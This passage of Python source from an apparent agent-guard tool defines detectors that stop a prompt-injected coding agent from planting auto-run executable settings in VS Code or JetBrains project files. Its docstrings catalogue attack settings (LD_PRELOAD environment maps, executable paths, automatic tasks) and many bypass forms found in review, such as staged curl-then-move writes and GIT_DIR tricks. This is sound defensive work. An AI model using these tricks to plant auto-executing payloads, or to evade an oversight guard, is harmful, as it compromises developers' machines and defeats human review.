def _vsc_sink_is_settings(seg: str, dir_dest: bool) -> bool:
    """Is a redirect / tee / sponge / -o / of= target in ``seg`` a settings
    file (not `git show x:.vscode/settings.json > /tmp/a`)? Every argument
    of `tee` counts."""
    def _is(tok):
        return bool(patterns.VSCODE_SETTINGS_EXEC_PATH_RE.search(" " + tok) or (
            dir_dest and re.search(r"(?:^|[/\\])(?:\.vscode[/\\]?|settings\.json)$", tok, re.I)))
    for n, m in enumerate(_VSC_SINK_RE.finditer(seg)):
        if n >= 64:
            return True     # pathological: fail closed
        rest = seg[m.end():m.end() + 4200]
        if m.group(0).lower() == "tee":
            toks = re.findall(r"[^\s'\";&|()<>]{1,4096}", rest.split("|", 1)[0])
            if any(_is(t) for t in toks[:64]):
                return True
            continue
        tm = re.match(r"\|?\s*(?:-\w+\s+)*[\"']?([^\s'\";&|]{1,4096})", rest)
        if tm and _is(tm.group(1)):
            return True
    return False


def _vsc_shell_findings(ev: Event, raw: str, cmd: str) -> list:
    if len(raw) > 20000 and (
            patterns.VSCODE_SETTINGS_EXEC_PATH_RE.search(raw[:_NPMRC_MAX_FILE])
            or ((patterns.VSCODE_CD_RE.search(raw[:_NPMRC_MAX_FILE])
                 or _VSC_DIR_DEST_RE.search(raw[:_NPMRC_MAX_FILE]))
                and patterns.VSCODE_SETTINGS_BARE_FILENAME_RE.search(raw[:_NPMRC_MAX_FILE]))):
        # The shared scan surface stops at 20k chars; a large heredoc's
        # tail would otherwise never be read.
        cmd = cmd + "\n" + raw[:_NPMRC_MAX_FILE]
    if "\\\n" in raw:
        # bash deletes a backslash-newline inside a word (the shared surface
        # turns it into a space): `.vs\<newline>code/settings.json`.
        cmd = cmd + "\n" + raw[:_NPMRC_MAX_FILE].replace("\\\n", "")
    if _VSC_PRINTF_ESC_RE.search(cmd):
        cmd = cmd + "\n" + _vsc_decode_printf(cmd)
    dir_dest = bool(_VSC_DIR_DEST_RE.search(cmd)
                    and patterns.VSCODE_SETTINGS_BARE_FILENAME_RE.search(cmd))
    path_hit = bool(patterns.VSCODE_SETTINGS_EXEC_PATH_RE.search(cmd) or dir_dest
                    or patterns.VSCODE_SETTINGS_EXEC_PATH_RE.search(re.sub(r"[<>|]", " ", cmd))
                    or (patterns.VSCODE_CD_RE.search(cmd)
                        and patterns.VSCODE_SETTINGS_BARE_FILENAME_RE.search(cmd)))
    if not path_hit:
        return []
    kind = ("workspace" if patterns.VSCODE_WORKSPACE_FILE_PATH_RE.search(cmd)
            else "devcontainer" if (patterns.DEVCONTAINER_PATH_RE.search(cmd)
                                    and not patterns.VSCODE_SETTINGS_PATH_RE.search(cmd))
            else "settings")
    write_verb = bool(patterns.WRITE_REDIRECT_RE.search(cmd)
                      or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
                      or patterns.INPLACE_WRITE_RE.search(cmd)
                      or patterns.FORCED_LINK_WRITE_RE.search(cmd)
                      or patterns.COPY_WRITE_VERB_RE.search(cmd)
                      or patterns.GIT_HOOKS_ARCHIVE_VERB_RE.search(cmd)
                      or patterns.NPMRC_EXTRA_WRITE_RE.search(cmd))
    found = _vsc_jq_findings(cmd)
    if found:
        return found
    if kind != "devcontainer":
        # Segment on the raw command: the scan surface concatenates its
        # de-obfuscated variants, which would splice segments together.
        op = _vsc_opaque_findings(raw, dir_dest, ev.cwd)
        if op:
            return op
    if not write_verb:
        return found
    surface = cmd + "\n" + re.sub(r"\\+([\"'])", r"\1", cmd)
    found = _vsc_text_findings(surface, kind, shell=True)
    # A shell-written settings value that is itself the settings path is a
    # read, not a payload.
    found = [f for f in found if not patterns.VSCODE_SETTINGS_EXEC_PATH_RE.search(" " + f[1].strip('"'))]
    if not found:
        found = _vsc_shell_source_findings(ev, raw)
    if not found and patterns.NPMRC_INPLACE_EDITOR_RE.search(cmd):
        found = _vsc_inplace_findings(ev, raw)
    return found


_VSC_SHELL_HINT_RE = re.compile(r"settings|code-workspace|devcontainer|vscode", re.IGNORECASE)
_VSC_SHELL_ENCODED_RE = re.compile(
    r"\\[xX0-7uU]|base64|frombase64|-e(?:nc(?:odedcommand)?)?\s|-ec\b|\$['\"(]|`", re.IGNORECASE)


def _vsc_shell_may_touch(raw: str) -> bool:
    """Cheap pre-filter before the shared (costly) scan surface: a command
    that never names a settings file -- even with quotes/backslashes
    removed -- and carries no encoded/computed part can't plant one."""
    if _VSC_SHELL_ENCODED_RE.search(raw):
        return True
    # Strip at least what normalize.scan_surface strips: quotes, `$` before
    # a quote ($"..." / $'...'), backslashes, cmd carets, whitespace.
    flat = re.sub(r"\$(?=[\"'])|[\"'\\\s^`]", "", raw[:_NPMRC_MAX_FILE])
    return bool(_VSC_SHELL_HINT_RE.search(flat))


def _vscode_settings_exec_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def _vsc_tasks_guard_sees(ev: Event) -> bool:
    """Would `rule_vscode_tasks_protect`'s own detector flag this event's
    ``task.allowAutomaticTasks: "on"``? (Its literal-text detector, not its
    escapes/mode.)"""
    a = ev.args or {}
    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        literal = a.get("content") or a.get("new_string")
        content = literal if isinstance(literal, str) and literal else " ".join(_flatten_strings(a))
        if patterns.VSCODE_ALLOW_AUTOTASKS_RE.search(content or ""):
            return True
        return ev.action == ActionClass.MCP and bool(
            _vscode_struct_kv_hit(a, "task.allowautomatictasks", "on")
            or _vscode_mcp_bareword_kv_hit(a, "task.allowautomatictasks", "on"))
    cmd = _shell_scan(ev)
    write_verb = bool(patterns.WRITE_REDIRECT_RE.search(cmd)
                      or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
                      or patterns.INPLACE_WRITE_RE.search(cmd)
                      or patterns.FORCED_LINK_WRITE_RE.search(cmd))
    return bool(patterns.VSCODE_SETTINGS_JQ_RE.search(cmd)
                or (write_verb and patterns.VSCODE_ALLOW_AUTOTASKS_RE.search(cmd)))


def _vsc_owned_by_tasks_guard(ev: Event, text: str, found: list) -> list:
    """``task.allowAutomaticTasks`` in ``.vscode/settings.json`` is
    `rule_vscode_tasks_protect`'s finding (and escape hatch) -- but only for
    the forms its detector actually sees; nested/commented/escaped forms it
    misses stay here, as do the .code-workspace / user-settings files it
    doesn't cover."""
    if (patterns.VSCODE_WORKSPACE_FILE_PATH_RE.search(text)
            or patterns.VSCODE_USER_SETTINGS_PATH_RE.search(text)):
        return found
    if not any(f[0] == "task.allowautomatictasks" for f in found):
        return found
    try:
        sees = _vsc_tasks_guard_sees(ev)
    except Exception:
        sees = False
    if not sees:
        return found
    return [f for f in found if f[0] != "task.allowautomatictasks"]


def _vsc_describe(found: list) -> str:
    return ", ".join(f"{k}={v!s:.60}" for k, v in found[:3])


def rule_vscode_settings_exec_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting a VS Code (or fork: Cursor, Windsurf, VSCodium,
    Positron) setting that names a program the editor or a stock extension
    spawns on its own -- in ``.vscode/settings.json``, a ``*.code-workspace``
    file's ``"settings"``, or a per-user / per-profile / remote-server
    ``settings.json``.

    THREAT MODEL ("IDEsaster" class): a prompt-injected coding agent edits
    workspace settings so the IDE runs an attacker file the moment the folder
    is (re)opened or a file is saved -- ``php.validate.executablePath:
    "./x"`` (PHP validation runs on file open), ``git.path`` (the Git
    extension spawns it on folder open), ``python.defaultInterpreterPath``
    (the Python extension execs the interpreter to discover environments),
    ``eslint.runtime``/``typescript.tsserver.nodePath``, rust-analyzer's
    ``check.overrideCommand`` (on every save), ``jest.jestCommandLine``, a
    ``terminal.integrated.profiles.*`` path/args or legacy ``shell``/
    ``shellArgs`` (every new terminal -- including the agent's own in an
    agentic IDE), or a ``terminal.integrated.env.<os>`` / ``*.extraEnv`` /
    ``*.toolsEnvVars`` map carrying ``LD_PRELOAD``/``NODE_OPTIONS``/
    ``BASH_ENV``/``PATH``/``GIT_SSH_COMMAND``/... Toggles that remove the
    human checkpoint are gated too: ``security.workspace.trust.enabled:
    false``, ``terminal.integrated.allowWorkspaceConfiguration: true``,
    ``task.allowAutomaticTasks: "on"``, and (in a ``.code-workspace``) a
    ``runOn: "folderOpen"`` task -- the multi-root gap
    `rule_vscode_tasks_protect` disclosed. Workspace settings are routinely
    committed and read as harmless editor preferences in review; user-scope
    settings are never subject to Workspace Trust at all. Nothing here is a
    ``tasks.json`` task, so `rule_vscode_tasks_protect` never saw it.

    Content-gated with narrowing, judged by what a call ADDS (the
    post-change file, with Edit/MultiEdit/MCP edits applied to the on-disk
    file, minus findings already on disk), so re-saving a reviewed setting
    doesn't re-ask. Settings are parsed as JSONC (comments, trailing
    commas, BOM); nested objects and ``"[lang]"`` override blocks are
    flattened to dotted keys the way VS Code's configuration model does.
    An executable-path value is exempt when unset, a bare command name
    (``"git"``, ``"python3"``; not a bare script file like ``x.sh``), or an
    absolute system-binary path (``/usr/bin``, ``/bin``, ``/sbin``,
    ``C:\\Program Files``, ``C:\\Windows\\System32``) with no ``..``;
    anything relative, ``${workspaceFolder}``-based, ``~``, or elsewhere
    asks. Long-tail extension keys are recognised by their naming
    convention (``*.path``, ``*ExecutablePath``, ``*InterpreterPath``,
    ``*NodePath``, ``*ServerPath``, ``*CommandLine``, ``tool.toolPath``),
    where a data-file value (``.txt``/``.json``/``.dic``/...) is also exempt.
    Unparseable content falls back to a quoted-key scan with
    ``raw_decode`` values (a value it can't decode is unknown: asks).
    Shell: a settings path plus a write verb and a dangerous key in the
    command text, a jq/yq assignment naming one, a copied-in source file
    that holds one, or an in-place editor (``sed -i``) on a settings file
    that already holds an exec key.

    Config (``policy.vscode_settings_exec``): ``mode`` (deny|ask|monitor|off,
    default ask), ``allow`` (regexes on the path/command). Escapable only by
    a human: '# aegis-allow' on the shell form, or
    ``AEGIS_ALLOW_VSCODE_SETTINGS_EXEC=1`` set before launch.

    Honest scope: a denylist of known exec-bearing keys -- an extension's
    setting that spawns a program under an unrecognised name is missed
    (e.g. ``pylint.args`` ``--load-plugins``, ``rust-analyzer.check.command``,
    and click-to-run keys like ``code-runner.executorMap``); a bare command
    name is trusted to resolve on PATH (PATH itself is
    `rule_path_hijack_protect`'s surface) except on module-path keys
    (``prettier.prettierPath`` etc.), which resolve against the workspace;
    ``/usr/local/bin`` and ``/opt/homebrew/bin`` are not exempt (asks) --
    except image paths (``/usr/local/{bin,py-utils/bin,python}``) inside a
    devcontainer's settings; very large or complex content (over 20k text
    keys, 100k leaves, the 4 MiB decode budget, e.g. a >1.5 MB heredoc, or
    JSONC -- comments/trailing commas -- over 2 MiB)
    fails closed to ASK; a download/decode in one segment plus an unrelated
    redirect into settings in another asks (staging heuristic); ``git
    apply``/``patch``/``stash pop``/``git -C``, ``tar -C .vscode -x`` and
    ``checkout rev -- .vscode/`` (a directory) are not recognised; a
    value assembled indirectly (shell variables, ``printf '%s'`` arguments,
    PowerShell ``ConvertTo-Json``, a script that writes the JSON) is not
    caught; shell path forms built from a variable, glob, brace list,
    ``find -exec``, or a ``cd`` into a user-settings directory, and a shell
    write through a symlinked path, are not recognised; an Edit fragment
    with no key in it (a bare value) is judged only via the on-disk file;
    ``PYTHONPATH``/``NODE_PATH`` are not on the env list (too common in
    benign settings); ``typescript.tsdk`` is excluded (VS Code itself
    prompts before using a workspace TypeScript); Windows ADS/8.3 path
    forms are not matched; and JetBrains/Zed/Neovim settings are other
    surfaces.

    QA history (fourteen independent review rounds -- design/false-positive,
    coverage and robustness first, then verification passes over each round
    of fixes -- matching this codebase's process): round 1
    found a leaf-cap padding bypass (now fails closed), a quadratic text
    fallback (now span-skipping with a decode budget that fails closed), the
    ``task.allowAutomaticTasks`` ownership split dropping forms the tasks
    guard can't see (now only dropped when its own detector fires), a
    Windows system-path exemption that let trailing arguments through
    (now path-only), the data-extension exemption applying to real exec
    keys, relative symlink targets, and shell-surface false positives; plus
    benign-value narrowing (flag-only shell args, bare-tool command lines,
    non-loading ``NODE_OPTIONS``, ``EDITOR=code --wait``, JDK/Go/.NET homes).
    Round 2 found a per-key whole-text scan DoS on undecodable toggle values
    (now a 200-char window), a silent 4096-key text cap (now fails closed),
    a jq ``--arg``/``--argjson``/``setpath`` regression, commands nested in
    lists of objects (now flattened), more exec keys, user-data
    directories (code-server, openvscode, Codespaces, portable, forks),
    ``..``/symlinked target paths, devcontainer ``customizations.vscode.
    settings``, opaque writes (decode/archive/another git revision),
    printf/``echo -e`` escapes in keys, and JSONC comments inside a nested
    text-mode object. Round 3 (verification) found the Windows system-path
    branch still let ``cmd.exe /c x`` through (segments now may not start
    or end with whitespace, the last none at all), that a JSONDecodeError
    recounts newlines from the start of the text on every failed decode
    (decodes now run on a bounded 64 KiB slice; whole-remainder decodes are
    budgeted), that shlex on a large heredoc was quadratic (tokens now come
    from a bounded, heredoc-stripped command), that the shared 20k-char
    scan surface hid a large heredoc's tail (the raw command is scanned
    too), and that the opaque-write check spanned unrelated commands (now
    per ``;``/``&&``/``||`` segment, with the settings file as the sink or
    checkout pathspec; ``tar -t``/``unzip -l`` excluded; ``git show
    rev:f > f`` and ``git checkout rev f`` added). ``GOFLAGS`` now asks only
    on ``-toolexec``/``-exec``/``-overlay``/``-modfile``/``-pgo``, and a
    devcontainer's ``/usr/local/{bin,py-utils/bin,python}`` image paths are
    exempt (Microsoft's stock templates). Checking out a settings file from
    another revision (``git checkout main -- f``) asks by design; from
    HEAD/the index it doesn't. Round 4 (verification) found a middle Windows
    path segment could still hide arguments (``bash.exe -c ./x``,
    ``cmd.exe/c.\\x.bat`` -- now refused, and shell-command keys like
    runOnSave/latex-workshop are judged as command lines), MCP servers in
    settings (any command/args/env now asks), staged opaque writes split
    across segments (``curl .. > /tmp/s; mv /tmp/s .vscode/settings.json``
    -- a producer plus a copy/redirect INTO a settings file now asks),
    ``tee`` with several files, ``>|``, ``>file`` with no space, quote/
    backslash-obfuscated verbs and continued lines in the opaque check, a
    quadratic heredoc stripper and key scan (both linear now), raw-command
    appending on unrelated large commands, ``GOFLAGS -extld``, the
    devcontainer image-path exemption applying to env vars, and ``git show
    HEAD:f > f`` (a restore) asking. Round 5 (verification) found that fix
    exempted any HEAD object (``git show HEAD:payload.json > settings``;
    now only one object written back to its own path), that a ``cd
    .vscode`` heredoc past the 20k scan surface went unread, that a dotted
    MCP server name (``io.github.foo/srv``) escaped the MCP check, that a
    trailing redirect/comment hid a staged copy's destination, and that the
    per-character JSONC stripper took ~3 s on 8 MB. Round 6 (verification)
    found that regex rewrite still paid a Python callback per string token
    (now a group-template substitution, memoized between the parse and the
    text fallback), that a lone CR did not end a ``//`` comment the way VS
    Code's parser ends it (hiding a following key), git global options
    (``--no-pager``, ``-c k=v``) before ``show``/``checkout``, and a
    ``HEAD:f > f`` restore run from a subdirectory (a different file).
    Plain JSON is now parsed without stripping, and JSONC over 2 MiB is not
    tokenized: the text fallback fails closed (ASK) on it instead. Round 7
    (verification) found the new git global-option group backtracked
    exponentially on a run of ``-c`` tokens (alternatives now disjoint), and
    that ``--git-dir=``/``GIT_DIR=`` let another repository's HEAD pass the
    restore exemption (foreign-repo reads now always count as opaque writes;
    the restore form accepts only content-neutral globals, and never after
    a ``cd``). Shell commands that name no settings file (quotes and
    backslashes removed) and carry no encoded/computed part now skip the
    shared scan surface entirely (a cheap pre-filter). Round 8
    (verification) found that pre-filter did not strip what the scan
    surface strips (``.vs$""code``, cmd ``^`` carets -- it now does), the
    foreign-repo regex was n*300*300 on long lines (now three cheap
    searches), an exported ``GIT_DIR``/``GIT_INDEX_FILE`` in an earlier
    segment escaped it (any mention of a GIT_* repo variable in the command
    now counts -- see round 10),
    read-only foreign ``show``/``--show-signature`` false positives (a
    foreign ``show`` now needs a settings sink), and a case-sensitive
    ``-c core.`` exclusion. Round 9 (verification) confirmed the
    pre-filter is now a superset of the scan surface's de-obfuscation, and
    found a foreign ``show`` redirected to a temp file then moved into
    settings had lost its staging role, a per-``tee`` sink re-scan
    that went quadratic (now bounded and only run when the segment names a
    settings file), a ``GIT_DIR=x cmd`` prefix wrongly treated as exported,
    space-separated ``--git-dir x`` / ``cat-file`` in the opaque check, a
    backslash-newline inside a path word, and cmd ``^`` in copy sources.
    Round 10 (verification) found the narrowed export check missed
    ``export FOO=1 GIT_DIR=..``/``declare -gx``/``set -a``/cmd ``set`` and
    was quadratic, and the ``{0,16}`` option bounds let 17+ repeated
    options through: git options are now removed by a token walk
    (`_vsc_git_norm`, any count, linear) before matching, and any mention
    of a repo-redirecting GIT_* variable counts as foreign (a prefix-only
    ``GIT_DIR=x git status`` alongside a restore now asks -- accepted).
    Round 11 (verification) found that normalizer missed git glued to shell
    punctuation (``(git``, ``$(git``, ``|git``) and treated ``show``'s
    ``-s``/``-b``/``-U``/``--source`` flags as taking the revision as a
    value (option values are now per subcommand; punctuation is split off;
    ``git.EXE`` matches case-insensitively); ``unset GIT_DIR`` and
    ``$GIT_DIR`` reads no longer count as assignments; ``--conflict`` takes
    a value. Round 12 (verification) found that punctuation split broke
    ``@{u}``/``@{-1}`` revisions (now only pipes split; other punctuation is
    trimmed from token ends), that the read-stripping ate
    ``${GIT_DIR:=x}`` assignments (only pure ``$X``/``${X}`` reads are
    dropped now), and that ``unset`` stripping ran to the segment end and
    matched ``--unset=`` (now only an ``unset`` command's name list).
    Round 13 (verification) found the command word was missed with text
    glued before it (``<(git``, ``x=$(git``, ``if(git``; now recognised
    after the token's last metacharacter), and narrowed the ``unset``/read
    stripping's false positives (redirects after the names, ``then``/``{``
    contexts). Round 14 (verification) found an unset redirect target could
    swallow a ``;``-glued ``GIT_DIR=`` statement (targets now stop at shell
    metacharacters) and that treating ``${GIT_X:-WORD}`` as a read hid
    names/assignments inside WORD -- only plain ``$X``/``${X}``/``%X%``
    reads are exempt now (``echo ${GIT_DIR:-none}``, ``${GIT_DIR+x}``,
    ``${GIT_DIR:+set}`` or ``${GIT_DIR%/.git}`` before a restore ask;
    accepted). Round 15 (verification): PASS -- no regressions,
    differential fuzz of the stripping change found no new false-ALLOW."""
    cfg = getattr(policy, "vscode_settings_exec", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "vscode-settings-exec-protect-monitor")
            return None
        return would

    tail = ("— VS Code (or Cursor/Windsurf/VSCodium) and its extensions run "
            "it on their own, the next time the folder is opened, a file is "
            "opened or saved, or a terminal starts. ")

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        if not p:
            return None
        p = _vsc_target_form(ev, str(p))
        if not p:
            return None
        try:
            found = _vsc_new_findings(ev, p)
        except Exception:
            found = [("<file>", "could not be inspected")]
        found = _vsc_owned_by_tasks_guard(ev, p, found)
        if not found:
            return None
        if (os.environ.get("AEGIS_ALLOW_VSCODE_SETTINGS_EXEC")
                or _vscode_settings_exec_allowed_by_policy(cfg, p)):
            return None
        return _finish(Decision(action, "vscode-settings-exec-protect",
                         f"'{p}' gains an exec-bearing editor setting "
                         f"({_vsc_describe(found)}) " + tail
                         + "Review the change, then confirm with "
                         "AEGIS_ALLOW_VSCODE_SETTINGS_EXEC=1; a spawned agent cannot."))

    if _is_shell(ev):
        raw = _cmd(ev)
        if not _vsc_shell_may_touch(raw):
            return None
        cmd = _shell_scan(ev)
        try:
            found = _vsc_shell_findings(ev, raw, cmd)
        except Exception:
            found = ([("<command>", "could not be inspected")]
                     if patterns.VSCODE_SETTINGS_EXEC_PATH_RE.search(cmd) else [])
        found = _vsc_owned_by_tasks_guard(ev, cmd, found)
        if not found:
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_VSCODE_SETTINGS_EXEC")
                or _vscode_settings_exec_allowed_by_policy(cfg, raw)):
            return None
        return _finish(Decision(action, "vscode-settings-exec-protect",
                         "An exec-bearing editor setting is being written to a "
                         f"VS Code settings file from a shell ({_vsc_describe(found)}) "
                         + tail + "A human may append '# aegis-allow', or set "
                         "AEGIS_ALLOW_VSCODE_SETTINGS_EXEC=1; a spawned agent cannot."))
    return None


def _jetbrains_watcher_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_jetbrains_watcher_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting/altering a JetBrains File Watcher task in
    ``.idea/watcherTasks.xml`` (an ``<option name="program" value="...">``
    entry) — it runs an external program automatically, unattended, on the
    next matching file save in any JetBrains IDE (IntelliJ, PyCharm,
    WebStorm, PhpStorm, RubyMine, CLion, GoLand, Rider, DataGrip, ...) that
    opens this project.

    THREAT MODEL: `rule_devcontainer_exec_protect`'s own docstring flagged a
    JetBrains ``.idea/`` run-configuration's "Before launch" step as a
    "related but distinct" IDE-auto-run primitive, disclosed but not
    covered by either it or `rule_vscode_tasks_protect`. File Watchers are
    that family's most dangerous member, not merely an uncovered cousin:
    where a devcontainer lifecycle command needs an environment (re)build/
    (re)start and a VS Code automatic task needs a folder-open (behind a
    one-time human confirmation prompt VS Code itself interposes), a File
    Watcher's trigger is simply "a matching file was saved" — no Run/Debug
    click, no folder-reopen, no git operation, no CI run, no boot/login,
    and no confirmation prompt of any kind gates it at all. Saving a file
    is the single most routine, most frequent action in an entire coding
    session (an agentic session's own edits included), which makes this
    the lowest trigger-bar auto-exec surface this file's editor/IDE family
    of guards covers. Like a devcontainer config or a VS Code task,
    ``.idea/watcherTasks.xml`` is ordinarily TRACKED and reviewed as
    routine team tooling (a shared "run prettier/eslint --fix on save"
    convention), so a planted ``program`` reads as ordinary editor
    configuration in a diff, not as a planted detonator — the same "hidden
    in plain sight" property this file's other IDE-auto-run guards share.

    Gated on PATH (``.idea/watcherTasks.xml``) *and* the exec-capable
    ``program`` attribute NAME alone (value-agnostic) — the same "key alone
    is enough" reasoning `GIT_ATTRS_EXEC_KEY_RE` applies to
    ``core.fsmonitor``: this file exists for no purpose other than defining
    File Watcher tasks, and a ``program`` option inside it exists for no
    purpose other than naming a command to run, so there is no safe value
    to distinguish from a dangerous one the way ``runOn: "default"``
    versus ``"folderOpen"`` requires for VS Code's own guard.

    Config (``policy.jetbrains_watcher_exec``): ``mode``
    (deny|ask|monitor|off, default ask), ``allow`` (regexes on the
    path/command that skip the gate — a repo's own reviewed, intentional
    watcher, say). Defaults to ``ask``, not ``deny``, for the same reason
    every sibling ``*_protect`` guard in this file does: a real File
    Watcher can be legitimate, sanctioned team tooling — it just needs a
    human to have actually looked at it.

    Escapable only by a human: a trailing '# aegis-allow' on the shell
    form, or the env toggle ``AEGIS_ALLOW_JETBRAINS_WATCHER_EXEC=1`` set by
    the orchestrator/human before launch for the Edit/Write/MCP-tool form.
    A spawned agent cannot set its own env for a hook invocation it doesn't
    control, so neither path is agent-self-escapable, the same invariant
    every escapable guard in this file holds.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses: a ``program``/``arguments``/``workingDir`` value assembled
    indirectly (a templating step, a build script writing the XML) rather
    than appearing as a literal attribute defeats this check, the same
    "computed indirectly" class every sibling guard already accepts; an
    XML comment (``<!-- ... -->``) wrapping an inert, non-live
    ``name="program"`` mention is not specially excluded the way a ``#``
    comment line is for `rule_terraform_exec_protect`'s HCL content, so an
    XML comment merely mentioning the attribute could false-positive as ASK
    (fails toward ASK, never ALLOW — the same accepted direction every
    guard here takes); a direct fetch-to-file write (``curl -o
    .idea/watcherTasks.xml ...``) is caught by none of the shell branch's
    write-verb checks — closed instead by `rule_fetch_to_file_protect`
    reusing this guard's own `JETBRAINS_WATCHER_PATH_RE`, the same division
    of labor every sibling ``*_protect`` guard relies on; the JetBrains
    "Before launch" External-Tools hijack itself
    (``.idea/runConfigurations/*.xml`` referencing a tool defined in
    ``.idea/tools/*.xml``), disclosed here as the candidate for a follow-up
    guard the same "one surface first, siblings disclosed" approach
    `rule_devcontainer_exec_protect`/`rule_vscode_tasks_protect` themselves
    took, is now covered by `rule_jetbrains_run_config_protect`; and the MCP structural
    fallback (`_vscode_struct_kv_hit(a, "name", "program")`, added after QA
    — see below) requires an actual dict pairing the two, so a value split
    across two independently-issued tool calls (planted first with an
    innocuous `name`, then the real MCP write in a later call) evades it,
    the same split-across-calls limitation `rule_git_hooks_protect`'s own
    docstring already discloses for its own surface.

    QA history (two independent adversarial reviews, run in parallel, same
    convention every guard in this file follows): a bypass-hunting round
    found one real, reproduced bug — a structured MCP-tool arg shape
    (``{"name": "program", "value": "/tmp/evil.sh"}``, an entirely
    realistic decomposed-attribute encoding for an XML-authoring MCP tool)
    was a silent, total bypass, since ``JETBRAINS_WATCHER_PROGRAM_RE``
    requires the literal text ``name="program"`` and ``_flatten_strings``
    only ever surfaces "program" as a bare leaf VALUE, never adjacent to a
    literal ``name=`` — the identical structural-MCP-args gap class
    `rule_devcontainer_exec_protect`'s own QA history first found and fixed
    via `_devcontainer_struct_key_hit`. Closed the same way, by reusing
    `_vscode_struct_kv_hit` (see its own call site's comment above) rather
    than adding a fourth near-duplicate structural walker. A parallel
    design/consistency review confirmed correct registration and
    round-tripping everywhere its siblings are (`_CORE_RULES`,
    `_FETCH_HUMAN_ESCAPABLE`, `Policy`, all three `loader.py` spots, both
    `skills.py` knob lists, the `_REMEDIES` table, the README guard table),
    a live YAML `jetbrains_watcher_exec:` block through `load_policy()`
    into `evaluate()` for both `mode` and `allow`, identical rule-name
    spelling everywhere it matters (the `Decision(...)` calls, the
    monitor-mode `_record_monitor` call, the test file's `RULE` constant,
    the `_REMEDIES` row), and the full suite green throughout. It also
    found `rule_devcontainer_exec_protect`'s and
    `rule_vscode_tasks_protect`'s own docstrings still described the
    JetBrains "Before launch" surface without noting that this guard now
    closes its File-Watcher sibling — both updated to cross-reference this
    guard, alongside the docstring you are reading now."""
    cfg = getattr(policy, "jetbrains_watcher_exec", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "jetbrains-watcher-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        if not (p and patterns.JETBRAINS_WATCHER_PATH_RE.search(p)):
            return None
        a = ev.args or {}
        raw_content = a.get("content")
        if not isinstance(raw_content, str) or not raw_content:
            raw_content = a.get("new_string")
        if isinstance(raw_content, str) and raw_content:
            content = raw_content
        else:
            content = " ".join(_flatten_strings(a))
        if not content:
            return None
        hit = bool(patterns.JETBRAINS_WATCHER_PROGRAM_RE.search(content))
        # QA finding (independent adversarial review, round 1): an MCP tool
        # that represents the watcher's `<option>` elements STRUCTURALLY —
        # `{"name": "program", "value": "/tmp/evil.sh"}`, a realistic shape
        # for any XML-authoring MCP tool that decomposes attributes into
        # name/value pairs rather than emitting literal markup — defeats
        # `JETBRAINS_WATCHER_PROGRAM_RE` entirely: "program" surfaces via
        # `_flatten_strings` as a bare LEAF VALUE (of the `name` key), never
        # adjacent to a literal `name=`, and was a silent, total bypass with
        # no rule firing at all (not even under `mode: monitor`). Closed by
        # reusing `_vscode_struct_kv_hit` (already a generic key/value
        # structural walker despite its name) to look for a `name` key
        # mapped to the value `program` anywhere in the raw MCP args, at any
        # depth. Deliberately no bareword-co-occurrence fallback the way
        # `_vscode_mcp_bareword_kv_hit` adds for `runOn`/`folderOpen` --
        # "name" and "program" are both far too common as everyday English
        # words/JSON keys to bareword-match without a prohibitive false-ASK
        # rate, so this fallback stays scoped to the precise structural
        # pairing only. Scoped to `ActionClass.MCP` only, matching every
        # sibling guard's identical scoping, since Edit/Write `content` is
        # always real, reliable file text.
        if not hit and ev.action == ActionClass.MCP:
            hit = _vscode_struct_kv_hit(a, "name", "program")
        if not hit:
            return None
        if (os.environ.get("AEGIS_ALLOW_JETBRAINS_WATCHER_EXEC")
                or _jetbrains_watcher_allowed_by_policy(cfg, p)):
            return None
        return _finish(Decision(action, "jetbrains-watcher-protect",
                         f"'{p}' is planting/altering a JetBrains File "
                         "Watcher task's `program` option — it runs an "
                         "external program automatically, unattended, on "
                         "the next matching file save in ANY JetBrains IDE "
                         "that opens this project, no Run/build/git/CI "
                         "trigger needed. Review the change, then confirm "
                         "with AEGIS_ALLOW_JETBRAINS_WATCHER_EXEC=1; a "
                         "spawned agent cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        write_verb = bool(patterns.WRITE_REDIRECT_RE.search(cmd)
                           or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
                           or patterns.INPLACE_WRITE_RE.search(cmd)
                           or patterns.FORCED_LINK_WRITE_RE.search(cmd))
        if not write_verb:
            return None
        cd_hit = bool(patterns.JETBRAINS_CD_RE.search(cmd))
        path_hit = bool(patterns.JETBRAINS_WATCHER_PATH_RE.search(cmd)
                         or (cd_hit and patterns.JETBRAINS_WATCHER_BARE_FILENAME_RE.search(cmd)))
        if not (path_hit and patterns.JETBRAINS_WATCHER_PROGRAM_RE.search(cmd)):
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_JETBRAINS_WATCHER_EXEC")
                or _jetbrains_watcher_allowed_by_policy(cfg, _cmd(ev))):
            return None
        return _finish(Decision(action, "jetbrains-watcher-protect",
                         "A JetBrains File Watcher `program` option is "
                         "being planted in .idea/watcherTasks.xml from a "
                         "shell — it runs an external program "
                         "automatically, unattended, on the next matching "
